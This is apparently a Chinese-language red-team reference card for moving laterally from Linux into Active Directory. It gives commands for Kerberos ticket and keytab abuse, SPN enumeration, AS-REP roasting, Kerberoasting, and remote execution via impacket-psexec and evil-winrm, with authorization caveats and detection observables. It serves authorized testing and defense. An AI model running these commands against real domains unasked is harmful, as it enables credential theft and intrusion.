# Linux 到 AD 横向（R-LAT-24）

- 服务：Kerberos、LDAP、SMB、WinRM、SSSD 与 SSH ｜ 端口：88/tcp、389/tcp、636/tcp、445/tcp、5985/tcp、5986/tcp ｜ 动作：查看与获取 Kerberos 票据、检查 keytab/SSSD 状态、查询 AD 对象、枚举 SPN 并验证 SMB/WinRM 横向 ｜ 工具：`kinit`、`klist`、`kvno`、`ktutil`、`ldapsearch`、`nxc`、`impacket-*`、`smbclient`、`evil-winrm`、`ssh` ｜ 适用系统与版本：Kali GNU/Linux Rolling（MIT Kerberos 1.22.3、OpenLDAP ldapsearch 2.6.14、Samba smbclient 4.25.1、impacket-scripts、nxc、evil-winrm 4.1；本地无域控） ｜ 前提：已取得授权域账户/票据或哈希；需要可达域控、正确 DNS 与时钟同步；本地 OpenSSH 构建可能不支持 GSSAPI；SSSD/sssctl/realm/adcli 本机未安装 ｜ 占位符：`<USER>`、`<REALM>`、`<PASSWORD>`、`<DOMAIN>`、`<DC_FQDN>`、`<DC_IP>`、`<BASE_DN>`、`<BIND_DN>`、`<SPN>`、`<USERS_FILE>`、`<HASH_FILE>`、`<TARGET_HOST>`、`<TARGET_USER>`、`<SSH_PORT>`、`<PRIVATE_KEY>`、`<KEYTAB>`、`<CCACHE>` ｜ 证据状态：靶场实测

## Kerberos 票据、keytab 与 SSH 选项

`klist`
条件：需要查看当前默认凭证缓存中的 TGT/服务票据时使用。
作用：列出 ccache 中的 principal 与票据；无缓存时输出 `No credentials cache found`，表示当前用户尚未取得票据。
`klist -c <CCACHE>`
条件：存在非默认票据缓存文件（例如导入的 ccache）时使用。
作用：读取指定 ccache 并显示票据；文件名错误时返回缓存不存在，不要把普通文件当票据。
`klist -k -t <KEYTAB>`
条件：已有 keytab 文件且需要检查其中 principal 与加密类型时使用；读取 keytab 属于敏感操作。
作用：列出 keytab 内的 `principal`、KVNO 与加密时间戳；文件不存在时返回 keytab not found。
`kinit -k -t <KEYTAB> <USER>@<REALM>`
条件：keytab 可用于该服务账号且 KDC 可达时使用；需授权测试该服务账号。
作用：使用 keytab 向 KDC 请求 TGT，成功后默认 ccache 中可出现对应票据；keytab 权限应限制为 600。
`kinit <USER>@<REALM>`
条件：域控 KDC 可达、DNS/时钟正确且账户口令已知时使用。
作用：请求初始 TGT 并写入默认 ccache；本地无 KDC 时返回找不到 KDC 的错误。
`kvno <SPN>`
条件：当前 ccache 中已有有效票据，需要为指定服务主体请求服务票据时使用。
作用：向 KDC 请求服务票据并显示 KVNO；无缓存或无 KDC 时失败。
`ssh -G -o PreferredAuthentications=gssapi-with-mic -p <SSH_PORT> <TARGET_USER>@<TARGET_HOST>`
条件：需要确认 SSH 客户端是否启用 GSSAPI 认证选项时使用；实际连接还需票据与目标支持。
作用：只解析客户端配置不连接目标；本机 OpenSSH 未编译 GSSAPI 支持时会报 `Unsupported option "gssapiauthentication"`，需改用支持 GSSAPI 的客户端。
`ssh -A -p <SSH_PORT> -i <PRIVATE_KEY> <TARGET_USER>@<TARGET_HOST> 'klist'`
条件：目标为允许 agent forwarding 的 Linux 跳板，且已取得可登录私钥时使用；跨平台场景需确认目标 sshd 配置。
作用：登录后查看远端票据缓存；`-A` 只转发 agent 认证接口，不会自动把本地 ccache 复制到远端。

判读：本机实测无缓存时 `klist` 返回 `No credentials cache found`，`kinit` 对不存在域返回 `Cannot find KDC for realm ...`，`kvno` 在无缓存时也会失败；`klist -k /etc/krb5.keytab` 在缺少 keytab 时明确报告文件不存在。本机 OpenSSH 10.6p1 对 `gssapiauthentication` 返回 `Unsupported option`，需要换用带 GSSAPI 支持的构建或使用 keytab/口令认证。`ktutil` 本机可用，SSSD 的 `sssctl`/`realm`/`adcli` 未安装；SSSD 与域加入检查按官方文档核对。

## LDAP 与 AD 对象查询

`ldapsearch -x -H ldap://<DC_FQDN> -D <BIND_DN> -w <PASSWORD> -b <BASE_DN> "(sAMAccountName=<USER>)"`
条件：域控 LDAP 可达且已有可绑定凭据时使用；明文 `-w` 会进入 shell 历史，受控环境优先用 `-y` 或交互输入。
作用：以指定 DN 绑定并查询目标 sAMAccountName 的用户属性；是否允许匿名 `-x` 由域控策略决定。
`ldapsearch -x -H ldap://<DC_FQDN> -b <BASE_DN> "(servicePrincipalName=*)" dn servicePrincipalName`
条件：需要枚举带 SPN 的对象时使用；匿名或普通账户能否读取由目录 ACL 决定。
作用：返回服务主体名与 DN，为后续 Kerberoasting 准备候选，但本身不导出票据。
`nxc ldap <DC_IP> -u <USER> -p <PASSWORD> -d <DOMAIN> --users`
条件：已有有效域凭据，且需要经 LDAP 枚举用户列表时使用。
作用：通过 LDAP 查询域用户及属性并输出摘要；凭据错误或 LDAP 不可达时返回认证/连接失败。
`sssctl domain-status <DOMAIN>`
条件：仅在安装了 SSSD 工具的主机且已加入该域时使用；本机未安装 `sssctl`，按文档核对。
作用：查看 SSSD 域在线状态、AD 提供者与服务器信息，用于判断 Linux 主机到域控的身份链路是否可用。

判读：本机 `ldapsearch` 为 OpenLDAP 2.6.14，`smbclient` 为 Samba 4.25.1，`nxc`/`evil-winrm` 与 `impacket-*` 已安装；真实域控上的查询、绑定与 SSSD 状态属于授权环境验证项，本地只核对工具版本、帮助与缺少域控时的失败分支。

## 离线票据、SPN 与横向执行

`impacket-GetNPUsers <DOMAIN>/ -usersfile <USERS_FILE> -dc-ip <DC_IP> -format hashcat -outputfile <HASH_FILE>`
条件：域控允许目标用户不需要预认证，且已获得授权测试用户列表时使用。
作用：为不要求预认证的账户请求 AS-REP，按 hashcat 格式写入文件；没有符合条件的用户时无有效哈希输出。
`impacket-GetUserSPNs <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -request`
条件：持有有效域凭据，且已授权枚举可 Kerberoast 的 SPN 时使用。
作用：查询用户 SPN 并为可攻击账户请求 TGS，输出哈希格式；没有可见 SPN 或权限不足时输出为空/失败。
`impacket-psexec <DOMAIN>/<USER>:<PASSWORD>@<TARGET_HOST>`
条件：已获得域凭据，目标允许 SMB 管理共享/服务创建，且明确授权测试时使用。
作用：通过 SMB 在目标启动临时服务执行命令；失败常见于权限不足、SMB 签名、防火墙或终端防护拦截。
`evil-winrm -i <TARGET_HOST> -u <USER> -p <PASSWORD>`
条件：目标开放 WinRM 5985/5986，且账户与授权范围允许时使用。
作用：通过 WinRM 建立 PowerShell 会话；与 SMB 路径互补，端口关闭或认证方式不支持时失败。
`sudo -n -l`
条件：在已入侵的 Linux 主机需要确认是否有可复用 sudo 规则以继续 kinit/ssh 或读取 keytab 时使用；需要口令的账户会直接失败。
作用：列出当前账户可执行的 sudo 命令；若规则允许无口令执行特定二进制，需按目标权限边界评估，不要把口令写入历史。

判读：本机实测 `impacket-GetNPUsers`、`impacket-GetUserSPNs`、`impacket-psexec`、`impacket-wmiexec` 帮助可用，`nxc --version` 首次运行会初始化配置目录，`evil-winrm --version` 返回 v4.1；`klist`、`kinit`、`kvno` 的无缓存/无 KDC 分支已实测。对真实域控执行 AS-REP/Kerberos/SPN/SMB/WinRM 操作需在隔离授权域完成，未在本机域控验证。

## 预期输出与失败分支

- `No credentials cache found`：尚未 kinit 或 ccache 未被当前会话使用；检查 `KRB5CCNAME` 与 `klist -c <CCACHE>`。
- `Cannot find KDC for realm`：DNS、`/etc/krb5.conf` 或域控地址配置错误，或目标域不可达；先核对 `<REALM>` 与 `<DC_IP>`。
- `Key table file ... not found`：keytab 路径错误或未部署；keytab 属于高敏凭据，只从授权位置读取。
- `Unsupported option "gssapiauthentication"`：本地 SSH 客户端未编译 GSSAPI；换用支持的客户端或走已授权的其他认证路径。
- LDAP/SMB 返回认证失败或超时：检查绑定 DN、口令、DNS、时钟偏差与 88/389/445 端口可达性。
- `impacket-*`/`evil-winrm` 无输出或失败：先校验 `<DOMAIN>`、`<DC_IP>`、`<TARGET_HOST>` 与目标协议；不要根据单次失败推断域控不存在。

## 对应检测观测

- 域控 4768/4769 事件：AS-REQ/TGS-REQ 的异常账户、服务主体、加密类型与来源主机；大量 AS-REP 请求可能对应 AS-REP roasting。
- LDAP 查询日志：`servicePrincipalName=*`、用户属性批量读取与绑定失败；SMB 445 与 WinRM 5985/5986 认证日志。
- Linux 侧 `/var/log/auth.log`、sshd 的 `Accepted publickey`/`gssapi-with-mic`、keytab 访问与 `klist`/`kinit` 命令历史。
- SSSD/域加入状态变化、`sudo -l` 调用记录与跨平台认证失败；终端防护对 `impacket` 或 `evil-winrm` 的网络行为告警。

## 来源与许可

- 工具版本：MIT Kerberos 1.22.3、ldapsearch 2.6.14、smbclient 4.25.1、OpenSSH 10.6p1、impacket-scripts、nxc、evil-winrm 4.1（Kali GNU/Linux Rolling 本地隔离环境，2026-12-23 实测）。
- MIT Kerberos `kinit`/`klist`/`kvno`/`ktutil` 手册；OpenLDAP `ldapsearch` 文档；Impacket 脚本帮助与官方文档；SSSD 官方文档（本机未安装，按文档核对）。
- 许可：MIT Kerberos MIT，OpenLDAP OpenLDAP Public License，Samba GPL-3.0，Impacket MIT，evil-winrm MIT，nxc BSD-3-Clause；实际目标需遵守授权范围。
